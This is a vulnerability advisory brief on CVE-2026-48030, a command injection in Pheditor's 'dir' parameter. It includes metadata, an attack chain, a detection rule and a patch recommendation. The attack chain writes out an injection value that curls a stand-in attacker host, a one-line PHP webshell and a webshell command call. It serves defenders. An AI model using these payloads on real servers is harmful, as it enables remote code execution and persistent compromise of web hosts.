---
brief_id: brief-2026-06-pheditor-rce
event_id: brief-2026-06-pheditor-rce
revision: 2
activity_at: "2026-06-14T13:32:29Z"
revision_history:
  - revision: 2
    at: "2027-01-02T06:47:53Z"
    checksum: sha256:1d5c041173f36cb9ee54ccb4ee7bee082fe6ebb798ae6bee815d99a8a516c76d
    summary: Refreshed derived CVE risk data
    changed_fields:
      - cves
      - priority
      - priority_score
      - priority_signals
    maintenance: true
title: Pheditor OS Command Injection (CVE-2026-48030) Leads to RCE
slug: 2026-06-pheditor-rce
description: An OS Command Injection vulnerability (CVE-2026-48030) in Pheditor's terminal action handler (pheditor.php) allows an authenticated user to inject shell metacharacters into the 'dir' POST parameter, bypassing the TERMINAL_COMMANDS whitelist and achieving full Remote Code Execution (RCE) with web server privileges, enabling deployment of persistent PHP webshells and complete server compromise.
date: "2026-06-14T13:32:29Z"
lastmod: "2027-01-02T05:15:27Z"
type: advisory
types:
  - advisory
severities:
  - critical
exploitation_evidence:
  status: unknown
cpes:
  - cpe:2.3:a:pheditor:pheditor:*:*:*:*:*:*:*:*
has_poc: true
poc_references:
  - https://sploitus.com/exploit?id=KITPLOIT:TOOLS-GITHUB-MUSLIMBEK-0X-CVE-2026-48030&utm_source=rss&utm_medium=rss
tags:
  - os-command-injection
  - rce
  - web-application
  - php
vendors:
  - Pheditor
products:
  - pheditor
product_versions:
  - product: pheditor
    range: <= 2.0.3
  - product: pheditor
    range: '>= 2.0.1, <= 2.0.3'
mitre_ttps:
  - tactic_id: TA0001
    tactic_name: Initial Access
    technique_id: T1190
    technique_name: Exploit Public-Facing Application
  - tactic_id: TA0002
    tactic_name: Execution
    technique_id: T1059
    technique_name: Command and Scripting Interpreter
    subtechnique_id: T1059.004
    subtechnique_name: Unix Shell
  - tactic_id: TA0002
    tactic_name: Execution
    technique_id: T1059
    technique_name: Command and Scripting Interpreter
    subtechnique_id: T1059.006
    subtechnique_name: Python
  - tactic_id: TA0003
    tactic_name: Persistence
    technique_id: T1505
    technique_name: Server Software Component
    subtechnique_id: T1505.003
    subtechnique_name: Web Shell
cve_verification:
  CVE-2026-48030:
    status: verified
    source: cve_program
    checked_at: 2027-01-02T05:15:27.044220527Z
cves:
  - id: CVE-2026-48030
    epss: 0.06221
    kev_status: "false"
references:
  - https://github.com/advisories/GHSA-jvc5-6g7q-c843
  - https://nvd.nist.gov/vuln/detail/CVE-2026-48030
  - https://sploitus.com/exploit?id=KITPLOIT:TOOLS-GITHUB-MUSLIMBEK-0X-CVE-2026-48030&utm_source=rss&utm_medium=rss
iocs:
  - type: domain
    value: attacker.com
  - type: domain
    value: ifconfig.me
ioc_counts:
  domain: 2
rules:
  - title: Detects CVE-2026-48030 Exploitation via Pheditor 'dir' parameter
    description: Detects CVE-2026-48030 exploitation - HTTP POST requests to pheditor.php with 'action=terminal' and shell metacharacters in the 'dir' parameter, indicating OS command injection attempt.
    platform: sigma
    severity: high
    tactics:
      - execution
      - initial_access
    techniques:
      - T1059.004
      - T1190
    data_sources:
      - webserver
rules_count: 1
updates:
  - at: "2027-01-02T05:15:27Z"
    level: L2
    summary: poc_available; added CVE-2026-48030
    sources:
      - sploitus
    source_urls:
      - https://sploitus.com/exploit?id=KITPLOIT:TOOLS-GITHUB-MUSLIMBEK-0X-CVE-2026-48030&utm_source=rss&utm_medium=rss
---

## Overview

A critical OS Command Injection vulnerability, tracked as CVE-2026-48030, has been identified in Pheditor versions 2.0.1 through 2.0.3. This flaw resides within the `terminal` action handler in `pheditor.php`, where the `dir` POST parameter is passed directly to `shell_exec()` without proper sanitization. This allows any authenticated user to inject shell metacharacters, effectively bypassing the intended `TERMINAL_COMMANDS` whitelist and executing arbitrary operating system commands with the privileges of the web server. This vulnerability enables attackers to deploy webshells, manipulate files, and potentially gain full control over the compromised server environment. The advisory was published on June 9, 2026, highlighting the severe risk this poses to affected installations.

## Attack Chain

1.  **Initial Access (Authentication)**: An attacker first authenticates to the Pheditor application using valid credentials, typically via a POST request to `pheditor.php` with a `pheditor_password` parameter.
2.  **CSRF Token Acquisition**: Upon successful authentication, the attacker retrieves a valid CSRF token from the application's HTML response, which is required for subsequent privileged actions.
3.  **Command Injection via `dir` parameter**: The attacker sends a POST request to `pheditor.php` with `action=terminal`, the obtained `token`, and a crafted `dir` parameter containing shell metacharacters and the desired command (e.g., `dir=/tmp; curl attacker.com #`). The unsanitized `dir` parameter bypasses existing security checks.
4.  **Arbitrary Command Execution**: The injected command is executed by the web server process, allowing the attacker to perform actions such as downloading files or executing system utilities.
5.  **Webshell Deployment**: The attacker leverages the command injection to write a PHP webshell to a web-accessible directory (e.g., `/var/www/html/shell.php`) using commands like `echo '<?php system($_GET["c"]);?>' > /path/to/shell.php`.
6.  **Webshell Activation and RCE**: The attacker then accesses the deployed webshell via a direct HTTP request (e.g., `http://TARGET/shell.php?c=id`), passing commands via the `c` GET parameter, achieving persistent Remote Code Execution with web server user privileges.

## Impact

The OS Command Injection (CWE-78) in Pheditor grants any authenticated user with terminal permissions (enabled by default) the ability to execute arbitrary OS commands as the web server user. This bypasses the `TERMINAL_COMMANDS` whitelist, allowing attackers to read, write, or delete any file accessible to the web server process. The compromise extends to deploying persistent PHP webshells in the webroot, which can lead to continued access and full Remote Code Execution. Consequently, this vulnerability could facilitate complete compromise of the hosting server and other co-located applications, resulting in data exfiltration, system defacement, or further lateral movement within the network.

## Recommendation

*   Immediately patch Pheditor to a version unaffected by CVE-2026-48030, which involves replacing `$dir` with `escapeshellarg($dir)` in `pheditor.php` around line 586, or upgrading to a fixed version if available.
*   Deploy the provided Sigma rules to your SIEM solution to detect exploitation attempts and post-exploitation activity.
*   Monitor web server access logs for requests matching patterns in "Detects CVE-2026-48030 Exploitation via Pheditor 'dir' parameter" and "Detects Web Shell Access via GET Parameter".
*   Enable `process_creation` logging on Linux web servers to detect suspicious command execution patterns as described in "Detects Webshell Creation on Linux Web Servers".
